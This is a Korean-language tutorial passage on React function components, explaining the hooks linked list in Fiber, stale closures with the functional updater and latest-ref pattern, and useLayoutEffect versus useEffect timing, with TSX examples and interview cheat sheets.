>   **A.** 배열 맨 앞에 항목이 삽입되면 `index`는 데이터 대신 자리 번호를 가리키므로 기존 0번 Fiber의 로컬 상태와 DOM 입력값이 새 항목에 잘못 바인딩되며, 반대로 선택 대상(`selectedUserId`)이 바뀔 때 폼 내부 상태를 깨끗이 초기화하고 싶다면 단일 컴포넌트에 `key={selectedUserId}`를 주어 의도적 리마운트를 유도합니다.
> * **Q. React Fiber에서 Render Phase와 Commit Phase를 엄격히 분리하고 컴포넌트 본문의 순수성을 강제하는 이유는 무엇인가요?**
>   **A.** Render Phase는 우선순위가 높은 입력에 밀려 언제든 중단·폐기·재실행될 수 있으므로 외부 상태 변이나 `fetch()`가 본문에 있으면 중복 실행·반쪽짜리 화면 노출이 발생하며, 계산이 끝난 뒤 중단 불가능한 Commit Phase에서만 `flags`를 따라 실제 DOM을 원자적으로 갱신해야 UI 일관성이 보장됩니다.
> * **Q. `useTransition`을 적용할 때 입력창 `<input>`의 `value` 상태와 필터링된 목록 상태를 분리해야 하는 이유와, `TransitionLane`의 기아(Starvation) 방어 원리는 무엇인가요?**
>   **A.** 입력창 `value` 상태까지 `startTransition`에 넣으면 타이핑 반영이 비긴급으로 밀려 커서와 IME 조합이 깨지므로 입력값은 `SyncLane`으로 즉시 갱신하고 무거운 목록 갱신만 전환으로 분리하며, 연속 입력에 밀려 만료 기한을 넘긴 `TransitionLane`은 React가 동기 우선순위로 강제 승격시켜 반드시 커밋되게 합니다.

---

# Part 3. 함수 컴포넌트 실행 모델과 Hooks · Effects 타이밍 (축 3)

## 구획 4. 렌더별 스코프 격리, Hooks 연결 리스트, 부수 효과 타이밍 (`3.1 → 3.4`)

<a id="render-scope-useref-and-useeffect"></a>
### `3.1` 선행 프리미티브 표면 계약: 렌더별 스코프와 `useRef` · `useEffect`

**인과 도입**
Part 2(`2.3`)에서 Render Phase는 오직 메모리 계산만 수행하는 순수 함수여야 하며, 실제 DOM 반영은 Commit Phase에서 일어난다는 불변식을 확인했습니다. 그렇다면 화면에 컴포넌트가 마운트된 이후 실제 DOM 노드에 포커스를 주거나, 타이머·네트워크·브라우저 전역 이벤트를 안전하게 연결하고 해제할 공식 통로가 필요합니다. 내부 자료구조를 해부하기에 앞서, 함수 컴포넌트의 스코프 실행 모델과 이를 보조하는 두 기본 Hook(`useRef`, `useEffect`)의 표면 계약을 먼저 확립합니다.

**내부 동작과 불변식**
객체지향 언어(TypeScript 클래스)에 익숙한 개발자가 React 함수 컴포넌트를 처음 접할 때 가장 먼저 교정해야 할 멘탈 모델은 **`this` 인스턴스 필드가 존재하지 않는다**는 점입니다. 클래스는 인스턴스 하나를 만들어 두고 내부 프로퍼티(`this.count`)를 제자리에서 계속 덮어쓰지만, 함수 컴포넌트는 상태가 바뀔 때마다 **함수 전체가 처음부터 다시 호출되며 매 호출마다 그 시점의 `props`와 `state` 상수를 담은 완전히 새로운 렉시컬 환경(스냅샷)이 생성**됩니다.

이 독립된 스냅샷들 사이에서 리렌더링 없이 가변 참조를 유지하거나 외부 시스템과 동기화하기 위해 두 가지 프리미티브가 제공됩니다.

1. **`useRef<T>(initialValue)` — 리렌더링을 유발하지 않는 영속 가변 상자**
   마운트 시 `{ current: initialValue }` 형태의 평범한 JS 객체를 딱 한 번 생성하고, 컴포넌트가 언마운트될 때까지 매 렌더마다 **동일한 메모리 주소의 객체**를 반환합니다.
   * **`useState`와의 결정적 차이:** `ref.current = nextValue`로 프로퍼티를 직접 수정해도 **React에 리렌더링이 예약되지 않습니다.** 화면 표시값과 무관한 내부 타이머 ID, 이전 렌더링 값 기록 등에 사용됩니다.
   * **실제 DOM 노드 바인딩:** 초기값을 `useRef<HTMLInputElement | null>(null)`로 만든 뒤 JSX 태그에 `<input ref={inputRef} />`처럼 전달하면, React가 Commit Phase의 `layout` 단계에서 생성된 실제 브라우저 DOM 인스턴스를 `inputRef.current`에 자동으로 넣어주고 언마운트 시 `null`로 비워줍니다.

2. **`useEffect(setup, dependencies?)` — Commit 이후 외부 시스템 동기화**
   Render Phase 밖에서 브라우저 API, 타이머, 서버 통신 등 부수 효과(Side Effect)를 실행하고 정리하는 표준 API입니다. 첫 번째 인자인 `setup` 함수는 화면 페인트가 끝난 뒤 실행되며, 선택적으로 **정리(Cleanup) 함수 `() => void`**를 반환할 수 있습니다. 두 번째 인자인 의존성 배열(`dependencies`)은 이전 렌더의 배열 원소들과 `Object.is`로 일일이 비교되어 재실행 여부를 결정합니다.
   * **의존성 배열 생략 (`useEffect(fn)`):** 마운트 직후 및 **모든 리렌더 커밋마다** 실행됩니다.
   * **빈 배열 (`useEffect(fn, [])`):** 최초 **마운트 직후 딱 1회** 실행되고, 컴포넌트가 **언마운트될 때** 클린업 함수가 1회 실행됩니다.
   * **값 지정 (`useEffect(fn, [userId, filter])`):** 마운트 직후 1회 실행되며, 이후 리렌더에서 `userId`나 `filter` 중 하나라도 `Object.is(prev, next) === false`로 바뀌었을 때만 **(1) 직전 렌더가 남긴 클린업 함수를 먼저 실행해 기존 연결을 끊은 뒤 → (2) 새 `setup` 함수를 실행**합니다.

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
모달이나 검색창이 열릴 때 자동으로 입력 커서를 위치시키고 `Escape` 키로 닫는 기능은 라이브 코딩의 단골 요구사항입니다. 이때 `addEventListener`만 등록하고 클린업 반환을 누락하면, 모달이 열리고 닫힐 때마다 죽은 리스너 수십 개가 `window`에 누적되어 메모리 누수(Memory Leak)와 중복 호출 장애를 일으킵니다.

```tsx
import { useEffect, useRef } from 'react';

export interface SearchModalProps {
  readonly isOpen: boolean;
  readonly onClose: () => void;
}

export function SearchModal({ isOpen, onClose }: SearchModalProps) {
  // 실제 HTMLInputElement 인스턴스를 담을 영속 가변 참조 상자
  const inputRef = useRef<HTMLInputElement | null>(null);

  useEffect(() => {
    if (!isOpen) return;

    // 1. Commit 완료 후 실제 브라우저 DOM 노드에 안전하게 명령형 포커스 부여
    inputRef.current?.focus();

    // 2. 외부 시스템(전역 window 이벤트) 구독
    const handleKeyDown = (e: KeyboardEvent) => {
      if (e.key === 'Escape') {
        onClose();
      }
    };
    window.addEventListener('keydown', handleKeyDown);

    // 3. Cleanup 함수: isOpen/onClose가 바뀌거나 컴포넌트가 언마운트될 때 리스너 즉시 회수
    return () => {
      window.removeEventListener('keydown', handleKeyDown);
    };
  }, [isOpen, onClose]);

  if (!isOpen) return null;

  return (
    <div role="dialog" aria-modal="true" aria-label="전역 검색">
      <input ref={inputRef} type="search" placeholder="검색어를 입력하세요 (ESC로 닫기)" />
    </div>
  );
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** 함수 컴포넌트는 매 렌더마다 독립된 렉시컬 스냅샷을 새로 만들며, 리렌더링 없는 가변 값 및 실제 DOM 참조 보존에는 `useRef`를, Commit 이후 외부 시스템 구독과 정리는 의존성 배열(`Object.is`) 기반의 `useEffect`와 클린업 함수를 사용합니다.
> * **[선택 기준 / 트레이드오프]** 값이 바뀔 때 화면이 다시 그려져야 하면 `useState`를, 화면과 무관하게 값만 조용히 유지하거나 DOM 노드를 가리켜야 하면 `useRef`를 선택합니다.
> * **[실무·코딩 체크리스트]** `useEffect` 안에서 `addEventListener`, `setInterval`, `WebSocket`, `IntersectionObserver`를 열었으면 반드시 대칭되는 해제 로직을 `return () => { ... }` 클린업으로 작성해야 합니다.

---

<a id="hooks-memoized-state-linked-list"></a>
### `3.2` `Fiber.memoizedState` 단방향 연결 리스트와 Hooks 호출 불변식

**인과 도입**
`useState`나 `useEffect`의 호출 시그니처를 보면 기묘한 점이 하나 있습니다. 한 컴포넌트 안에서 `useState('')`, `useState(0)`, `useEffect(...)`를 연달아 호출하는데도, 우리는 각 Hook을 구분할 **문자열 키(Key)나 변수 이름을 인자로 전혀 넘기지 않습니다**. 이름표도 없는 함수 호출들이 어떻게 매 리렌더마다 자기 상태를 정확히 찾아오는지 이해하려면 `FiberNode` 내부의 저장 구조를 열어봐야 합니다.

**내부 동작과 불변식**
함수 컴포넌트의 모든 Hook 데이터(`useState`, `useRef`, `useEffect` 등)는 전역 변수가 아니라 해당 컴포넌트에 대응하는 **`FiberNode.memoizedState` 프로퍼티에 `next` 포인터로 줄줄이 엮인 단방향 연결 리스트(Singly Linked List)**로 저장됩니다.

각 Hook 노드는 `{ memoizedState, baseState, queue, next }` 형태의 객체이며, 마운트와 리렌더 시 서로 다른 내부 디스패처 함수를 통해 순회됩니다.
1. **초기 마운트 (`mountWorkInProgressHook`):** 컴포넌트 함수가 처음 실행되면서 첫 번째 Hook을 만나면 `Hook #1` 노드를 생성해 `Fiber.memoizedState` 헤드에 연결합니다. 이어서 두 번째, 세 번째 Hook이 호출될 때마다 새 노드를 만들어 직전 노드의 `next` 포인터(`workInProgressHook.next = newHook`) 끝에 차례대로 매답니다.
2. **리렌더 업데이트 (`updateWorkInProgressHook`):** 이후 리렌더링이 발생하면 React는 `current` Fiber의 `memoizedState` 연결 리스트 맨 앞에서 출발해, 컴포넌트 코드에서 Hook이 하나씩 호출될 때마다 내부 커서 포인터를 **`currentHook = currentHook.next`로 정확히 한 칸씩 전진**시키며 기존 상태를 복제해 옵니다.
3. **유일한 식별자는 호출 인덱스:** 즉, React 내부에서 각 Hook은 이름이나 타입이 아니라 **"이번 렌더링에서 몇 번째로 호출되었는가"라는 호출 순서**만으로 자신의 상태 노드를 식별합니다.

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
만약 개발자가 `if (isLoggedIn) { const [profile, setProfile] = useState(null); }`처럼 **조건문, 반복문, 또는 조기 반환(`if (loading) return <Spinner/>;`) 뒤쪽**에 Hook을 작성하면 연결 리스트 불변식이 즉각 붕괴합니다.

예를 들어 첫 렌더(`isLoggedIn === true`)에서는 `[0: useState(profile)] -> [1: useEffect(analytics)]` 2칸짜리 리스트가 생성되었습니다. 그런데 다음 렌더에서 로그아웃(`isLoggedIn === false`)되어 `if`문을 건너뛰고 곧바로 `useEffect`가 호출되면, `updateWorkInProgressHook` 커서는 이번 호출이 **0번 자리**라고 믿고 직전 렌더의 `0번 노드`(`useState` 데이터)를 꺼내 `useEffect`에 매칭시켜 버립니다. 상태 타입이 완전히 뒤엉키며 리스트 끝에서 개수가 맞지 않는 순간 React는 `Rendered fewer/more hooks than during the previous render` 런타임 에러를 던지고 앱을 중단시킵니다.

따라서 모든 Hook은 반드시 **함수 컴포넌트 최상위 레벨에서 매 렌더마다 동일한 개수와 순서로 무조건 호출**되어야 하며, 조건부 분기는 Hook의 바깥이 아니라 **Hook 내부 본문(또는 하위 컴포넌트 분리)**으로 밀어 넣어야 합니다.

```typescript
// 1. React 내부 Fiber.memoizedState 연결 리스트 순회 메커니즘 (핵심 축소판)
interface HookNode {
  memoizedState: unknown;
  queue: unknown[] | null;
  next: HookNode | null;
}

interface HookHostFiber {
  memoizedState: HookNode | null;
  alternate: HookHostFiber | null;
}

let currentlyRenderingFiber: HookHostFiber;
let currentHook: HookNode | null = null;
let workInProgressHook: HookNode | null = null;

export function updateWorkInProgressHook(): HookNode {
  // 직전 렌더(current)의 연결 리스트에서 순서대로 딱 한 칸씩만 전진
  const nextCurrentHook =
    currentHook === null
      ? currentlyRenderingFiber.alternate?.memoizedState ?? null
      : currentHook.next;

  if (nextCurrentHook === null) {
    // 이전 렌더보다 더 많은 Hook이 호출됨 -> 순서 불변식 위반!
    throw new Error('Rendered more hooks than during the previous render.');
  }

  currentHook = nextCurrentHook;
  const newHook: HookNode = {
    memoizedState: currentHook.memoizedState,
    queue: currentHook.queue,
    next: null,
  };

  if (workInProgressHook === null) {
    currentlyRenderingFiber.memoizedState = newHook;
  } else {
    workInProgressHook.next = newHook;
  }
  workInProgressHook = newHook;
  return workInProgressHook;
}
```

```tsx
import { useEffect, useState } from 'react';

// 2. 실무 빈출 버그(Early Return 뒤 Hook 호출)와 올바른 구조 수정
export function UserDashboard({ userId }: { userId: string | null }) {
  // [정석] 조기 반환(return)보다 위에 모든 Hook을 고정 순서로 선언
  const [tab, setTab] = useState<'overview' | 'activity'>('overview');

  useEffect(() => {
    // 조건부 실행이 필요하면 Hook 호출 자체를 감싸지 말고 Hook 내부에서 분기
    if (!userId) return;
    fetch(`/api/users/${encodeURIComponent(userId)}/visit`, { method: 'POST' });
  }, [userId]);

  // 모든 Hook 호출이 끝난 뒤에 조건부 UI 조기 반환 수행
  if (!userId) {
    return <p>로그인이 필요합니다.</p>;
  }

  return (
    <section>
      <button type="button" onClick={() => setTab('activity')}>활동 내역 보기</button>
      <p>현재 탭: {tab}</p>
    </section>
  );
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** 함수 컴포넌트의 모든 Hook은 `Fiber.memoizedState`에 `next` 포인터로 연결된 단방향 연결 리스트에 저장되어 오직 호출 순서 인덱스로만 식별되므로, 조건문·반복문·조기 반환 뒤에 Hook을 두면 리스트 순회 포인터가 밀려 상태 매칭이 파괴됩니다.
> * **[선택 기준 / 트레이드오프]** 연결 리스트 구조는 문자열 키 해시 탐색 없이 포인터 전진만으로 `O(1)`에 상태를 읽고 메모리 크기가 작지만, 그 대가로 정적 호출 순서 규칙(`Rules of Hooks`)을 개발자와 린터(`eslint-plugin-react-hooks`)가 엄격히 지켜야 합니다.
> * **[실무·코딩 체크리스트]** 무거운 하위 Hook들이 특정 조건에서만 실행되기를 원한다면 조건문 안에 Hook을 넣는 대신 **조건부로 마운트되는 별도의 자식 컴포넌트(`{isLoggedIn && <AuthenticatedPanel/>}`)**로 분리합니다.

---

<a id="stale-closure-functional-updater-ref"></a>
### `3.3` Stale Closure 발생 원리와 함수형 업데이터 · `useRef` 최신 참조 패턴

**인과 도입**
Part 1(`0.4`)의 **렉시컬 클로저**와 `3.1`의 **렌더별 독립 스냅샷**, 그리고 **`useEffect` 의존성 배열**이 맞물릴 때, 프론트엔드 실무 장애와 라이브 코딩 디버깅 문제 부동의 1위인 **Stale Closure(오래된 클로저)** 버그가 발생합니다.

**내부 동작과 불변식**
함수 컴포넌트가 리렌더링될 때마다 해당 렌더링 시점의 `state`와 `props`는 그 호출 스코프에 묶인 상수가 됩니다. 만약 `useEffect(..., [])`처럼 빈 의존성 배열(또는 누락된 의존성 배열)로 등록한 `setInterval`이나 이벤트 리스너가 바깥의 `count` 변수를 직접 읽는다면 어떤 일이 벌어질까요?

1. **스냅샷 고착 현상:** 마운트 직후(렌더 #1, `count === 0`) 생성된 `setInterval` 콜백의 숨김 환경 참조(`[[Environment]]`)는 **렌더 #1의 렉시컬 환경**에 영구 고정됩니다.
2. **갱신 유실:** 1초 뒤 콜백이 `setCount(count + 1)`을 실행해 화면이 렌더 #2(`count === 1`)로 넘어가더라도, 의존성 배열이 `[]`이므로 타이머는 재설치되지 않고 계속 **렌더 #1의 클로저(`count === 0`)** 안에서 돕니다. 결국 2초 뒤, 3초 뒤에도 계속 `setCount(0 + 1)`만 호출하여 화면 숫자가 영원히 `1`에서 멈추거나 이전 입력 상태를 덮어쓰는 버그가 터집니다.

이 문제를 해결하는 두 가지 표준 무기는 목적에 따라 명확히 구분됩니다.

* **해법 1 — 함수형 업데이터 (`setState(prev => next)`):**
  다음 상태가 **직전 상태(`prev`)에만 의존해 계산**될 때 사용합니다. `setCount(count + 1)`처럼 클로저 변수를 읽는 대신 `setCount(prev => prev + 1)` 함수를 넘기면, React는 클로저 스냅샷과 무관하게 `Hook.queue`에 기록된 **가장 최신 상태값을 `prev` 인자로 주입**해 계산하므로 빈 의존성 배열 안에서도 항상 정확한 증감이 보장됩니다.
* **해법 2 — `useRef` 최신 참조 동기화 (Latest Ref 패턴):**
  단순 상태 증감이 아니라, 타이머나 웹소켓 연결을 끊고 재연결하지 않은 채 **외부에서 주입된 최신 콜백(`onTick`)이나 다른 여러 `props`/`state` 값을 읽기만 해야 할 때** 사용합니다. `useRef`가 반환하는 상자 객체의 메모리 주소는 첫 렌더부터 끝까지 동일하므로, 매 커밋마다 `savedCallbackRef.current = onTick`으로 상자 안 내용물만 최신 함수로 갈아끼우면 오래된 클로저 내부에서도 `savedCallbackRef.current()`를 통해 항상 최신 스냅샷에 접근할 수 있습니다. (단, Part 2의 Render 순수성 규칙을 지키기 위해 `ref.current` 대입 역시 렌더 본문이 아닌 Effect 내부에서 동기화합니다.)

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
라이브 코딩 면접에서 *"초당 1씩 증가하되, 부모가 내려주는 최신 `step` 크기와 `onMilestone` 콜백이 바뀌어도 타이머 주기가 초기화(리셋)되지 않는 스톱워치를 구현하라"*는 문제가 자주 출제됩니다. 의존성 배열에 `[step, onMilestone]`을 그대로 넣으면 값이 바뀔 때마다 `clearInterval` → `setInterval`이 재실행되어 0.9초 흐른 타이머가 다시 0초부터 세는 박자 밀림 버그가 생기므로, 아래처럼 두 해법을 결합해 해결합니다.

```tsx
import { useEffect, useRef, useState } from 'react';

// 1. 안티패턴: 빈 의존성 배열이 첫 렌더의 count(0) 스냅샷만 영원히 포획 (Stale Closure)
export function BrokenCounter() {
  const [count, setCount] = useState(0);

  useEffect(() => {
    const timerId = window.setInterval(() => {
      // 항상 첫 렌더 스코프의 count(0)만 읽어 0 + 1 = 1에서 멈춤!
      setCount(count + 1);
    }, 1000);
    return () => window.clearInterval(timerId);
  }, []);

  return <span>고장난 카운터: {count}</span>;
}

// 2. 라이브 코딩 실전 표준: 함수형 업데이터 + Latest Ref 패턴 결합
export interface LiveTimerProps {
  readonly step: number;
  readonly isRunning: boolean;
  readonly onTick?: (nextValue: number) => void;
}

export function DriftFreeStopwatch({ step, isRunning, onTick }: LiveTimerProps) {
  const [elapsed, setElapsed] = useState(0);

  // 타이머 재설치 없이 최신 props를 읽기 위한 가변 참조 상자
  const latestPropsRef = useRef({ step, onTick });

  // 매 커밋마다 최신 step과 onTick 스냅샷을 단일 ref 객체에 동기화
  useEffect(() => {
    latestPropsRef.current = { step, onTick };
  }, [step, onTick]);

  useEffect(() => {
    if (!isRunning) return;

    const timerId = window.setInterval(() => {
      const { step: currentStep, onTick: currentOnTick } = latestPropsRef.current;

      // 함수형 업데이터(prev)로 최신 큐 상태를 보장하면서 최신 step 적용
      setElapsed((prev) => {
        const next = prev + currentStep;
        currentOnTick?.(next);
        return next;
      });
    }, 1000);

    return () => window.clearInterval(timerId);
  }, [isRunning]); // step이나 onTick이 바뀌어도 인터벌 박자는 리셋되지 않음!

  return <div>경과 값: {elapsed}</div>;
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** 함수 컴포넌트는 매 렌더마다 새 렉시컬 스코프를 생성하므로 의존성이 고정된 비동기 콜백이 과거 렌더 변수를 붙잡으면 Stale Closure가 발생하며, 상태 전이는 `setState(prev => ...)` 함수형 업데이터로, 재구독 없는 최신 값 조회는 `useRef` 동기화 패턴으로 해결합니다.
> * **[선택 기준 / 트레이드오프]** 값이 바뀔 때 기존 구독을 끊고 새로 연결하는 것이 맞다면(예: 채팅방 `roomId` 변경) 의존성 배열에 그대로 넣고, 연결이나 타이머 주기를 유지한 채 최신 핸들러만 호출해야 한다면 `useRef`로 분리합니다.
> * **[실무·코딩 체크리스트]** `eslint-plugin-react-hooks`의 `exhaustive-deps` 경고를 귀찮다고 주석(`eslint-disable`)으로 끄는 순간 99% 확률로 Stale Closure 버그로 직결됩니다.

---

<a id="uselayouteffect-vs-useeffect-cls"></a>
### `3.4` `useLayoutEffect` vs `useEffect`: 페인트 전후 타이밍과 시각적 깜빡임(CLS) 제어

**인과 도입**
`3.1`에서 배운 `useEffect`는 대부분의 네트워크 요청이나 이벤트 구독에 완벽히 동작합니다. 그러나 툴팁, 드롭다운 메뉴, 팝오버처럼 **"일단 DOM을 먼저 붙여 실제 가로·세로 픽셀 크기를 측정한 뒤, 화면 밖으로 삐져나가면 좌표를 다시 계산해 배치해야 하는 UI"**에 `useEffect`를 쓰면 사용자 눈에 요소가 순간이동하는 깜빡임이 발생합니다. 이 한 프레임의 틈을 메우기 위해 Commit Phase의 실행 시점을 세밀하게 가르는 두 번째 Effect 훅이 **`useLayoutEffect`**입니다.

**내부 동작과 불변식**
`useLayoutEffect(setup, deps)`의 함수 시그니처와 클린업 사용법은 `useEffect`와 100% 동일하지만, 구획 1(`0.0`)의 **브라우저 페인트(Paint)**를 기준으로 실행 시점이 갈립니다.

| 비교 항목 | `useLayoutEffect` (내부 플래그 `HookLayout`) | `useEffect` (내부 플래그 `HookPassive`) |
| :--- | :--- | :--- |
| **실행 시점** | Commit Phase의 DOM 수정 직후, **브라우저가 화면을 페인트하기 직전** | 보통 브라우저가 **화면 페인트를 완료한 이후** (단, 클릭 같은 이산 이벤트로 발생한 렌더에서는 React가 Passive Effect를 페인트 전에 동기적으로 플러시할 수 있음) |
| **스케줄링 방식** | **동기(Synchronous) 실행** — 끝날 때까지 브라우저 페인트 차단 | **비동기(Asynchronous) 실행** — 페인트를 먼저 양보한 뒤 실행 |
| **내부 `setState` 호출 시** | 페인트 전에 즉시 동기 리렌더·커밋까지 마쳐 **최종 보정된 화면만 1회 페인트** | 초기 프레임이 먼저 눈에 그려진 뒤 두 번째 프레임이 그려져 **시각적 깜빡임(Flicker)** 발생 |
| **표준 용도** | `getBoundingClientRect()` 등 **DOM 레이아웃 측정 및 페인트 전 위치·스크롤 보정** | 데이터 페칭, 로깅, 타이머, 전역 이벤트 구독 등 **일반 부수 효과 전반** |

전체 실행 순서를 단일 타임라인으로 이으면 다음과 같습니다.
**Render Phase 완료 → Commit `mutation`(실제 DOM 변경 + 이전 `useLayoutEffect` 클린업) → Commit `layout`(새 `useLayoutEffect` 동기 실행) → [브라우저 화면 Paint] → 비동기 스케줄러(이전 `useEffect` 클린업 → 새 `useEffect` 실행)**.

**실무 장애 시나리오 & 라이브 코딩 레퍼런스**
양쪽 방향 모두 오용 시 명확한 장애가 발생합니다.
1. **레이아웃 보정에 `useEffect` 오용 (CLS · Flicker 발생):** 버튼 아래에 툴팁을 띄울 때 초기 좌표 `top: 0, left: 0`으로 마운트한 뒤 `useEffect`에서 버튼 위치를 재서 옮기면, 브라우저는 화면 좌상단 `(0, 0)`에 툴팁이 붙은 프레임을 실제로 모니터에 한 번 페인트한 직후 버튼 아래로 이동시켜 화면이 번쩍거리고 누적 레이아웃 이동(CLS) 지표가 악화됩니다.
2. **일반 작업에 `useLayoutEffect` 남용 (INP 악화 · SSR 경고):** 반대로 무거운 연산이나 일반 로직을 습관적으로 `useLayoutEffect`에 넣으면 그 함수가 끝날 때까지 브라우저의 픽셀 페인트가 통째로 블로킹되어 초기 화면 표시와 상호작용 응답성(INP)이 크게 느려집니다. 또한 Part 5에서 다룰 **서버 사이드 렌더링(SSR)** 환경에서는 서버에 측정할 브라우저 DOM이 아예 존재하지 않으므로 `useLayoutEffect`가 실행될 수 없어 프레임워크 경고가 발생합니다.

아래 코드는 라이브 코딩과 디자인 시스템 실무에서 바로 쓰이는 **뷰포트 경계 충돌 감지 툴팁**의 정석 구현입니다.

```tsx
import { useLayoutEffect, useRef, useState, type ReactNode, type RefObject } from 'react';

export interface SmartTooltipProps {
  readonly anchorRef: RefObject<HTMLElement | null>;
  readonly gapPx?: number;
  readonly children: ReactNode;
}

export function SmartTooltip({ anchorRef, gapPx = 8, children }: SmartTooltipProps) {
  const tooltipRef = useRef<HTMLDivElement | null>(null);
  const [coords, setCoords] = useState<{ top: number; left: number }>({ top: 0, left: 0 });

  // 브라우저가 첫 픽셀을 그리기 전에 동기적으로 크기를 측정하고 좌표를 확정함 -> 깜빡임 0회
  useLayoutEffect(() => {
    const anchorEl = anchorRef.current;
    const tooltipEl = tooltipRef.current;
    if (!anchorEl || !tooltipEl) return;

    const anchorRect = anchorEl.getBoundingClientRect();
    const tooltipRect = tooltipEl.getBoundingClientRect();

    // 기본은 타깃 요소 아래쪽에 배치하되, 뷰포트 하단을 벗어나면 위쪽으로 자동 뒤집기(Flip)
    const fitsBelow = anchorRect.bottom + gapPx + tooltipRect.height <= window.innerHeight;
    const nextTop = fitsBelow
      ? anchorRect.bottom + gapPx
      : Math.max(8, anchorRect.top - gapPx - tooltipRect.height);

    // 우측 뷰포트 잘림 방지 보정
    const nextLeft = Math.min(
      anchorRect.left,
      Math.max(8, window.innerWidth - tooltipRect.width - 8),
    );

    setCoords({ top: nextTop, left: nextLeft });
  }, [anchorRef, gapPx, children]);

  return (
    <div
      ref={tooltipRef}
      role="tooltip"
      style={{
        position: 'fixed',
        top: 0,
        left: 0,
        // Part 1(0.1) 불변식 적용: top/left 직접 변경 대신 GPU Composite 속성인 transform으로 배치
        transform: `translate3d(${coords.left}px, ${coords.top}px, 0)`,
      }}
    >
      {children}
    </div>
  );
}
```

> **10초 치트시트 (Quick Recall)**
> * **[면접 1문장 핵심 답변]** `useLayoutEffect`는 Commit 직후 브라우저 페인트 전에 동기 실행되어 DOM 측정 및 깜빡임 없는 레이아웃 보정에 쓰이고, `useEffect`는 페인트 완료 후 비동기로 실행되어 화면 렌더링을 막지 않아야 하는 일반 부수 효과에 쓰입니다.
> * **[선택 기준 / 트레이드오프]** 기본값은 항상 페인트를 방해하지 않는 `useEffect`로 시작하고, "화면에 그려진 DOM 크기를 읽어서 즉시 스타일/위치를 고치지 않으면 시각적 깜빡임이 생기는 경우"에만 제한적으로 `useLayoutEffect`로 승격합니다.
> * **[실무·코딩 체크리스트]** SSR 호환 컴포넌트 라이브러리에서 `useLayoutEffect`를 써야 할 때는 `typeof window !== 'undefined' ? useLayoutEffect : useEffect`(Isomorphic Layout Effect 패턴)로 서버 경고를 회피합니다.

---

### 구획 4 — 10초 치트시트 & 면접 방어선

| 구분 축 | 핵심 동작 메커니즘 | 프로덕션 장애 시나리오 | 실무 방어 패턴 |
| :--- | :--- | :--- | :--- |
| **렌더별 스냅샷 & useRef/useEffect 계약** | 함수 컴포넌트는 `this` 없이 호출마다 새 렉시컬 환경을 만들며, `useRef`는 리렌더를 유발하지 않는 영속 가변 상자(`{ current }`)를, `useEffect`는 Commit 이후 `Object.is` 의존성 비교 기반 외부 동기화를 제공함 | `useEffect`에서 `window.addEventListener`·타이머·옵저버를 등록한 뒤 클린업 함수를 반환하지 않아 모달 개폐나 리렌더마다 죽은 리스너가 누적되어 메모리 누수와 중복 호출 발생 | 화면 반영 여부에 따라 `useState`와 `useRef`를 구분하고, `useEffect`에서 구독·타이머를 열면 반드시 대칭되는 해제 로직을 `return () => { ... }` 클린업으로 반환 |
| **Fiber.memoizedState 연결 리스트 & Hook 규칙** | 컴포넌트의 모든 Hook 노드는 `FiberNode.memoizedState`에 `next` 포인터로 연결된 단방향 연결 리스트로 저장되며, 리렌더 시 이름표 없이 오직 호출 순서 커서(`currentHook.next`)로만 매칭됨 | `if` 조건문, 반복문, 조기 `return` 뒤쪽에 Hook을 선언하면 렌더마다 호출 수가 달라져 연결 리스트 포인터가 어긋나고 `Rendered fewer/more hooks` 런타임 에러로 크래시 발생 | 모든 Hook은 컴포넌트 최상위에서 고정 순서로 호출하고, 조건부 로직은 Hook 본문 내부로 밀어 넣거나 조건부로 마운트되는 별도의 하위 컴포넌트로 분리 |
| **Stale Closure & 최신 상태 동기화** | `useEffect(..., [])`처럼 의존성이 고정된 비동기 콜백의 `[[Environment]]`는 최초 생성 시점의 렉시컬 스코프에 고정되므로, 이후 리렌더로 바뀐 `state`·`props`를 읽지 못하고 초기 스냅샷만 참조함 | `setInterval` 내부에서 `setCount(count + 1)`을 호출해 영원히 `0 + 1 = 1`에 머물거나, 최신 `step`·`onTick`을 반영하려고 의존성 배열에 그대로 넣어 1초 타이머 박자가 매번 리셋됨 | 직전 상태 기반 갱신은 `Hook.queue` 최신 값을 주입받는 `setState(prev => ...)` 함수형 업데이터를 쓰고, 재구독 없이 최신 값·콜백만 읽을 때는 `useRef`를 Effect에서 동기화하는 Latest Ref 패턴 적용 |
| **useLayoutEffect vs useEffect 타이밍** | Commit `mutation` 후 페인트 직전에 `useLayoutEffect`(`HookLayout`)가 동기로 실행되고, 브라우저 화면 `Paint` 이후 비동기 스케줄러에서 `useEffect`(`HookPassive`)가 실행됨 | 툴팁·팝오버 위치 보정에 `useEffect`를 써서 `(0, 0)` 초기 위치가 1프레임 페인트된 뒤 이동해 깜빡임(CLS)이 발생하거나, 일반 무거운 로직에 `useLayoutEffect`를 남용해 페인트 블로킹(INP 악화)·SSR 경고 유발 | 기본값은 페인트를 막지 않는 `useEffect`를 쓰고, DOM 크기 측정(`getBoundingClientRect()`) 후 페인트 전 즉시 좌표 보정이 필수인 경우만 `useLayoutEffect`(SSR 호환 시 Isomorphic 패턴) 제한 사용 |

> **면접 꼬리질문 1문장 방어선**
> * **Q. Hook 호출 시 문자열 키를 넘기지 않는데도 React가 각 `useState`의 값을 혼동하지 않는 이유와, 조기 반환(`early return`) 뒤에 Hook을 두면 안 되는 이유는 무엇인가요?**
>   **A.** 모든 Hook 노드는 `Fiber.memoizedState` 단방향 연결 리스트에 호출 순서대로 연결되어 리렌더 시 `currentHook = currentHook.next`로만 순회되므로, 조건문이나 조기 반환 뒤에 Hook을 두어 호출 순서나 개수가 달라지면 리스트 커서가 어긋나 상태가 뒤섞이거나 런타임 에러가 발생합니다.
> * **Q. 타이머(`setInterval`) 주기를 리셋하지 않으면서 부모가 내려주는 최신 `step`과 콜백을 반영해야 할 때, 함수형 업데이터와 `useRef`를 어떻게 조합하나요?**
>   **A.** 이전 상태값의 연속 증감은 `setState(prev => prev + ...)` 함수형 업데이터로 클로저 의존을 제거하고, `step`과 콜백은 `useRef` 상자에 Effect 커밋마다 동기화해 타이머 의존성 배열에서 빼면 인터벌을 끊고 재설치하지 않고도 최신 값을 읽을 수 있습니다.
